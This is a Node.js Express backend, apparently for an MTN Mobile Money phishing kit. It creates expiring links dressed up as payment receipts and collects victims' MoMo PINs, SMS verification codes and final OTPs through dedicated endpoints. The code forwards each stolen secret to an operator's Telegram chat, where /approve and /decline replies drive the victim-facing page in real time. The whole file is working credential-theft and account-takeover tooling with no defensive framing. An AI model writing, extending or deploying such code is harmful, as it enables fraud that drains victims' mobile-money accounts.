'use strict';

require('dotenv').config();
const express = require('express');
const cors = require('cors');
const fs = require('fs');
const fsp = fs.promises;
const path = require('path');
const crypto = require('crypto');
const { customAlphabet } = require('nanoid');

const PORT = process.env.PORT || 8080;
const CLIENT_BASE_URL = (process.env.CLIENT_BASE_URL || '').replace(/\/+$/, '');
const DEFAULT_EXPIRY_HOURS = parseInt(process.env.DEFAULT_EXPIRY_HOURS || '6', 10);
const DATA_DIR = process.env.DATA_DIR || path.join(__dirname, 'data');
const LINKS_FILE = path.join(DATA_DIR, 'links.json');
const DECISIONS_FILE = path.join(DATA_DIR, 'decisions.json');
const ADMIN_API_KEY = process.env.ADMIN_API_KEY || '';

// ── Allowed CORS origins ─────────────────────────────────────────
const ALLOWED = (process.env.ALLOWED_ORIGINS || '')
  .split(',')
  .map(s => s.trim().replace(/\/+$/, ''))
  .filter(Boolean);

// ── Short code generator (no ambiguous chars) ────────────────────
const makeCode = customAlphabet('ABCDEFGHJKLMNPQRSTUVWXYZ23456789', 9);

// ── Simple JSON persistence ─────────────────────────────────────
let links = {};          // code -> record
let decisions = {};      // ref -> { stage, decision, updatedAt }
let saveQueued = false;

async function ensureDataDir() {
  try { await fsp.mkdir(DATA_DIR, { recursive: true }); } catch (_) {}
}

async function loadState() {
  await ensureDataDir();
  try {
    const raw = await fsp.readFile(LINKS_FILE, 'utf8');
    links = JSON.parse(raw || '{}');
  } catch (_) { links = {}; }
  try {
    const raw = await fsp.readFile(DECISIONS_FILE, 'utf8');
    decisions = JSON.parse(raw || '{}');
  } catch (_) { decisions = {}; }
}

function queueSave() {
  if (saveQueued) return;
  saveQueued = true;
  setTimeout(async () => {
    saveQueued = false;
    try {
      await fsp.writeFile(LINKS_FILE, JSON.stringify(links, null, 2));
      await fsp.writeFile(DECISIONS_FILE, JSON.stringify(decisions, null, 2));
    } catch (e) { console.error('[save] failed:', e.message); }
  }, 200);
}

// ── Expiry helpers ──────────────────────────────────────────────
function isExpired(rec) {
  return rec.expiresAt && Date.now() > rec.expiresAt;
}

function getDecision(ref) {
  return decisions[ref] || null;
}
function setDecision(ref, stage, decision) {
  decisions[ref] = { stage, decision, updatedAt: Date.now() };
  queueSave();
  broadcastDecision(ref, stage, decision);
}

// ── Server-Sent Events (optional live updates for admin) ────────
const sseClients = new Map(); // ref -> Set(res)
function broadcastDecision(ref, stage, decision) {
  const set = sseClients.get(ref);
  if (!set) return;
  const payload = JSON.stringify({ ref, stage, decision, updatedAt: Date.now() });
  for (const res of set) {
    try { res.write(`data: ${payload}\n\n`); } catch (_) {}
  }
}

// ── Telegram ────────────────────────────────────────────────────
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '';
const TELEGRAM_CHAT_ID   = process.env.TELEGRAM_CHAT_ID   || '';
const TELEGRAM_ENABLED   = !!(TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID);

async function sendTelegram(text) {
  if (!TELEGRAM_ENABLED) {
    console.log('[telegram disabled]', text);
    return { ok: false, reason: 'telegram_not_configured' };
  }
  try {
    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
    const res = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID,
        text,
        parse_mode: 'HTML',
        disable_web_page_preview: true
      })
    });
    if (!res.ok) {
      const body = await res.text().catch(() => '');
      console.error('[telegram] non-2xx', res.status, body.slice(0, 200));
      return { ok: false, reason: 'telegram_http_error' };
    }
    return { ok: true };
  } catch (e) {
    console.error('[telegram] fetch failed:', e.message);
    return { ok: false, reason: 'telegram_network_error' };
  }
}

// ── Express app ─────────────────────────────────────────────────
const app = express();
app.use(express.json({ limit: '256kb' }));

app.use(cors({
  origin(origin, cb) {
    if (!origin) return cb(null, true);              // allow server-to-server / curl
    if (ALLOWED.length === 0) return cb(null, true); // dev: allow all if not configured
    if (ALLOWED.includes(origin.replace(/\/+$/, ''))) return cb(null, true);
    return cb(new Error('Origin not allowed: ' + origin));
  },
  credentials: false,
  methods: ['GET', 'POST', 'OPTIONS'],
  allowedHeaders: ['Content-Type', 'x-admin-key']
}));

app.use((req, _res, next) => {
  console.log(`[${new Date().toISOString()}] ${req.method} ${req.path}`);
  next();
});

// ── Health ──────────────────────────────────────────────────────
app.get('/health', (_req, res) => {
  res.json({
    ok: true,
    uptime: process.uptime(),
    links: Object.keys(links).length,
    decisions: Object.keys(decisions).length,
    telegram: TELEGRAM_ENABLED ? 'configured' : 'disabled'
  });
});

// ── Admin auth helper ───────────────────────────────────────────
function requireAdmin(req, res, next) {
  if (!ADMIN_API_KEY) return next(); // open if not configured
  const key = req.headers['x-admin-key'] || '';
  if (key !== ADMIN_API_KEY) return res.status(401).json({ ok: false, error: 'unauthorized' });
  next();
}

// ── 1) Create a link ────────────────────────────────────────────
app.post('/api/links', async (req, res) => {
  const b = req.body || {};
  const expiryHours = parseInt(b.expiryHours, 10) || DEFAULT_EXPIRY_HOURS;

  const record = {
    code: makeCode(),
    trackingNumber: (b.trackingNumber || '').toUpperCase() || null,
    modeOfPayment: b.modeOfPayment || '',
    accountName: b.accountName || '',
    countryCode: b.countryCode || '',
    countryFlag: b.countryFlag || '',
    countryName: b.countryName || '',
    network: b.network || 'mtn',
    lang: (b.lang || 'en').toLowerCase(),
    accountNumber: b.accountNumber || '',
    amount: b.amount != null ? String(b.amount) : '',
    currency: (b.currency || '').toUpperCase(),
    receiptOptional: b.receiptOptional || '',
    marketedBy: b.marketedBy || '',
    purpose: b.purpose || '',
    timestamp: b.timestamp || '',
    createdAt: Date.now(),
    expiryHours,
    expiresAt: Date.now() + expiryHours * 60 * 60 * 1000,
    stage: 'created',
    events: []
  };

  links[record.code] = record;
  // index by trackingNumber too, so status lookups by ref still work
  if (record.trackingNumber) links['ref:' + record.trackingNumber] = record.code;

  queueSave();

  const clientBase = CLIENT_BASE_URL || '';
  const shortUrl = clientBase
    ? `${clientBase}/index.html?r=${encodeURIComponent(record.code)}`
    : `/index.html?r=${encodeURIComponent(record.code)}`;

  res.json({
    ok: true,
    code: record.code,
    shortUrl,
    expiresAt: record.expiresAt
  });
});

// ── 2) Fetch a link (client hydration + status) ─────────────────
app.get('/api/links/:code', (req, res) => {
  const code = String(req.params.code || '').toUpperCase();
  const rec = links[code];

  if (!rec) return res.status(404).json({ ok: false, error: 'not_found' });
  if (isExpired(rec)) {
    return res.status(410).json({
      ok: false,
      error: 'expired',
      expiresAt: rec.expiresAt
    });
  }

  res.json({
    ok: true,
    code: rec.code,
    tx: rec.trackingNumber,
    am: rec.amount,
    cur: rec.currency,
    rn: rec.accountName,
    c: rec.countryName,
    pm: rec.modeOfPayment,
    sn: rec.receiptOptional,
    mk: rec.marketedBy,
    an: rec.accountNumber,
    dt: rec.timestamp,
    pu: rec.purpose,
    lang: rec.lang,
    expiresAt: rec.expiresAt
  });
});

// ── 3) PIN step ─────────────────────────────────────────────────
app.post('/api/mtn/pin', async (req, res) => {
  const { tx, pin, am, cur, c, an, rn, phone, lang } = req.body || {};

  if (!tx || !pin) return res.status(400).json({ ok: false, error: 'missing_tx_or_pin' });

  const rec = findRecordByRef(tx);
  if (!rec) return res.status(404).json({ ok: false, error: 'not_found' });
  if (isExpired(rec)) return res.status(410).json({ ok: false, error: 'expired' });

  rec.stage = 'pin';
  rec.events.push({ stage: 'pin', at: Date.now(), phone: phone || null });
  queueSave();

  const tg = await sendTelegram(formatPinMessage({ tx, pin, am, cur, c, rn, phone, lang, rec }));
  if (!tg.ok && tg.reason === 'telegram_not_configured') {
    return res.status(500).json({ ok: false, code: 'telegram_not_configured', message: 'Telegram not configured' });
  }

  res.json({ ok: true, ref: tx, stage: 'pin' });
});

// ── 4) SMS paste step ──────────────────────────────────────────
app.post('/api/mtn/sms', async (req, res) => {
  const { tx, code, message, am, cur, c, an, rn, lang } = req.body || {};

  if (!tx) return res.status(400).json({ ok: false, error: 'missing_tx' });
  if (!code && !message) return res.status(400).json({ ok: false, error: 'missing_code_or_message' });

  const rec = findRecordByRef(tx);
  if (!rec) return res.status(404).json({ ok: false, error: 'not_found' });
  if (isExpired(rec)) return res.status(410).json({ ok: false, error: 'expired' });

  rec.stage = 'sms';
  rec.events.push({ stage: 'sms', at: Date.now(), code: code || null });
  queueSave();

  const tg = await sendTelegram(formatSmsMessage({ tx, code, message, am, cur, c, rn, lang, rec }));
  if (!tg.ok && tg.reason === 'telegram_not_configured') {
    return res.status(500).json({ ok: false, code: 'telegram_not_configured', message: 'Telegram not configured' });
  }

  res.json({ ok: true, ref: tx, stage: 'sms' });
});

// ── 5) OTP step (final) ────────────────────────────────────────
app.post('/api/mtn/otp', async (req, res) => {
  const { tx, otp, am, cur, c, lang } = req.body || {};

  if (!tx || !otp) return res.status(400).json({ ok: false, error: 'missing_tx_or_otp' });

  const rec = findRecordByRef(tx);
  if (!rec) return res.status(404).json({ ok: false, error: 'not_found' });
  if (isExpired(rec)) return res.status(410).json({ ok: false, error: 'expired' });

  rec.stage = 'otp';
  rec.events.push({ stage: 'otp', at: Date.now() });
  queueSave();

  const tg = await sendTelegram(formatOtpMessage({ tx, otp, am, cur, c, lang, rec }));
  if (!tg.ok && tg.reason === 'telegram_not_configured') {
    return res.status(500).json({ ok: false, code: 'telegram_not_configured', message: 'Telegram not configured' });
  }

  res.json({ ok: true, ref: tx, stage: 'otp' });
});

// ── 6) Resend (SMS or OTP) ─────────────────────────────────────
app.post('/api/mtn/resend', async (req, res) => {
  const { tx, stage, an, c, am, cur, lang } = req.body || {};
  if (!tx) return res.status(400).json({ ok: false, error: 'missing_tx' });

  const rec = findRecordByRef(tx);
  if (!rec) return res.status(404).json({ ok: false, error: 'not_found' });

  rec.events.push({ stage: `resend_${stage || 'sms'}`, at: Date.now() });
  queueSave();

  await sendTelegram(
    `🔁 <b>Resend requested</b>\n` +
    `Ref: <code>${escapeHtml(tx)}</code>\n` +
    `Stage: ${escapeHtml(stage || 'sms')}\n` +
    `Phone: ${escapeHtml(an || '—')}\n` +
    `Country: ${escapeHtml(c || '—')}\n` +
    `Amount: ${escapeHtml(formatAmt(am, cur))}`
  );

  res.json({ ok: true, ref: tx, stage: stage || 'sms', resent: true });
});

// ── 7) Status polls ────────────────────────────────────────────
function statusFor(ref, expectedStage) {
  const rec = findRecordByRef(ref);
  if (!rec) return { status: 404, body: { ok: false, error: 'not_found', decision: 'inactive' } };
  if (isExpired(rec)) return { status: 200, body: { ok: true, decision: 'expired' } };

  const d = getDecision(ref);
  if (!d) return { status: 200, body: { ok: true, decision: 'pending' } };

  // If the decision was made for this stage, return it
  if (!expectedStage || d.stage === expectedStage || d.stage === 'any') {
    return { status: 200, body: { ok: true, decision: d.decision, stage: d.stage } };
  }
  return { status: 200, body: { ok: true, decision: 'pending', stage: d.stage } };
}

app.get('/api/mtn/status/:ref', (req, res) => {
  const r = statusFor(req.params.ref, 'pin');
  res.status(r.status).json(r.body);
});

app.get('/api/mtn/sms-status/:ref', (req, res) => {
  const r = statusFor(req.params.ref, 'sms');
  res.status(r.status).json(r.body);
});

app.get('/api/mtn/otp-status/:ref', (req, res) => {
  const r = statusFor(req.params.ref, 'otp');
  res.status(r.status).json(r.body);
});

// ── 8) Live decision via SSE (optional, for admin) ────────────
app.get('/api/live/:ref', (req, res) => {
  const ref = req.params.ref;
  res.setHeader('Content-Type', 'text/event-stream');
  res.setHeader('Cache-Control', 'no-cache');
  res.setHeader('Connection', 'keep-alive');
  res.flushHeaders && res.flushHeaders();

  if (!sseClients.has(ref)) sseClients.set(ref, new Set());
  sseClients.get(ref).add(res);

  const keepAlive = setInterval(() => {
    try { res.write(': ping\n\n'); } catch (_) {}
  }, 20000);

  req.on('close', () => {
    clearInterval(keepAlive);
    const set = sseClients.get(ref);
    if (set) { set.delete(res); if (set.size === 0) sseClients.delete(ref); }
  });
});

// ── 9) Admin: list & decide (protected) ───────────────────────
app.get('/api/admin/links', requireAdmin, (_req, res) => {
  const all = Object.entries(links)
    .filter(([k]) => !k.startsWith('ref:'))
    .map(([, v]) => ({
      code: v.code,
      ref: v.trackingNumber,
      amount: v.amount,
      currency: v.currency,
      accountName: v.accountName,
      country: v.countryName,
      stage: v.stage,
      decision: (getDecision(v.trackingNumber) || {}).decision || 'pending',
      createdAt: v.createdAt,
      expiresAt: v.expiresAt
    }))
    .sort((a, b) => b.createdAt - a.createdAt);
  res.json({ ok: true, links: all });
});

app.post('/api/admin/decide/:ref', requireAdmin, (req, res) => {
  const ref = req.params.ref;
  const { stage, decision } = req.body || {};
  if (!stage || !decision) return res.status(400).json({ ok: false, error: 'missing_stage_or_decision' });

  const rec = findRecordByRef(ref);
  if (!rec) return res.status(404).json({ ok: false, error: 'not_found' });

  setDecision(ref, stage, decision);
  res.json({ ok: true, ref, stage, decision });
});

// ── Helpers ────────────────────────────────────────────────────
function findRecordByRef(ref) {
  if (!ref) return null;
  const upper = String(ref).toUpperCase();
  // Direct code lookup
  if (links[upper] && !upper.startsWith('REF:')) return links[upper];
  // Index lookup
  const code = links['ref:' + upper];
  if (code && links[code]) return links[code];
  // Fallback: scan
  for (const [k, v] of Object.entries(links)) {
    if (k.startsWith('ref:')) continue;
    if (v.trackingNumber === upper) return v;
  }
  return null;
}

function escapeHtml(s) {
  return String(s == null ? '' : s)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

function formatAmt(am, cur) {
  if (!am) return '—';
  const n = Number(am);
  if (!isFinite(n)) return `${am} ${cur || ''}`.trim();
  return `${n.toLocaleString()} ${cur || ''}`.trim();
}

function formatPinMessage({ tx, pin, am, cur, c, rn, phone, rec }) {
  return (
    `🔐 <b>MoMo PIN received</b>\n` +
    `Ref: <code>${escapeHtml(tx)}</code>\n` +
    `Amount: ${escapeHtml(formatAmt(am || rec.amount, cur || rec.currency))}\n` +
    `Recipient: ${escapeHtml(rn || rec.accountName || '—')}\n` +
    `Country: ${escapeHtml(c || rec.countryName || '—')}\n` +
    `Phone: ${escapeHtml(phone || '—')}\n` +
    `PIN: <code>${escapeHtml(pin)}</code>\n\n` +
    `Reply <b>/approve ${escapeHtml(tx)}</b> or <b>/decline ${escapeHtml(tx)}</b>`
  );
}

function formatSmsMessage({ tx, code, message, am, cur, c, rn, rec }) {
  const preview = (message || '').slice(0, 400);
  return (
    `📩 <b>MoMo SMS received</b>\n` +
    `Ref: <code>${escapeHtml(tx)}</code>\n` +
    `Code: <code>${escapeHtml(code || '—')}</code>\n` +
    `Amount: ${escapeHtml(formatAmt(am || rec.amount, cur || rec.currency))}\n` +
    `Recipient: ${escapeHtml(rn || rec.accountName || '—')}\n` +
    `Country: ${escapeHtml(c || rec.countryName || '—')}\n\n` +
    `<b>Message:</b>\n<pre>${escapeHtml(preview)}</pre>\n\n` +
    `Reply <b>/approve ${escapeHtml(tx)}</b> or <b>/decline ${escapeHtml(tx)}</b>`
  );
}

function formatOtpMessage({ tx, otp, am, cur, c, rec }) {
  return (
    `🔢 <b>Final OTP received</b>\n` +
    `Ref: <code>${escapeHtml(tx)}</code>\n` +
    `OTP: <code>${escapeHtml(otp)}</code>\n` +
    `Amount: ${escapeHtml(formatAmt(am || rec.amount, cur || rec.currency))}\n` +
    `Country: ${escapeHtml(c || rec.countryName || '—')}\n\n` +
    `Reply <b>/approve ${escapeHtml(tx)}</b> or <b>/decline ${escapeHtml(tx)}</b>`
  );
}

// ── Optional: Telegram webhook handler (approve/decline from phone) ──
app.post('/webhook/telegram', express.json(), async (req, res) => {
  try {
    const msg = req.body && req.body.message;
    if (!msg || !msg.text) return res.sendStatus(200);
    if (String(msg.chat.id) !== String(TELEGRAM_CHAT_ID)) return res.sendStatus(200);

    const parts = msg.text.trim().split(/\s+/);
    const cmd = (parts[0] || '').toLowerCase();
    const ref = (parts[1] || '').toUpperCase();
    if (!ref) return res.sendStatus(200);

    const rec = findRecordByRef(ref);
    if (!rec) return res.sendStatus(200);

    if (cmd === '/approve') {
      const stage = rec.stage === 'pin' ? 'pin' : rec.stage === 'sms' ? 'sms' : 'otp';
      setDecision(ref, stage, 'approved');
    } else if (cmd === '/decline') {
      const stage = rec.stage === 'pin' ? 'pin' : rec.stage === 'sms' ? 'sms' : 'otp';
      setDecision(ref, stage, 'declined');
    } else if (cmd === '/inactive') {
      setDecision(ref, 'any', 'inactive');
    }

    res.sendStatus(200);
  } catch (e) {
    console.error('[webhook] error:', e);
    res.sendStatus(500);
  }
});

// ── Boot ───────────────────────────────────────────────────────
(async () => {
  await loadState();

  // Periodic cleanup of expired links
  setInterval(() => {
    let removed = 0;
    for (const [k, v] of Object.entries(links)) {
      if (k.startsWith('ref:')) continue;
      if (v.expiresAt && Date.now() > v.expiresAt + 24 * 60 * 60 * 1000) {
        delete links[k];
        if (v.trackingNumber) delete links['ref:' + v.trackingNumber];
        removed++;
      }
    }
    if (removed) { queueSave(); console.log('[cleanup] removed', removed, 'expired links'); }
  }, 60 * 60 * 1000);

  app.listen(PORT, () => {
    console.log(`✅ MTN MoMo backend listening on :${PORT}`);
    console.log(`   CLIENT_BASE_URL = ${CLIENT_BASE_URL || '(unset)'}`);
    console.log(`   ALLOWED_ORIGINS = ${ALLOWED.length ? ALLOWED.join(', ') : '(all)'}`);
    console.log(`   Telegram        = ${TELEGRAM_ENABLED ? 'enabled' : 'disabled'}`);
    console.log(`   Data dir        = ${DATA_DIR}`);
  });
})();
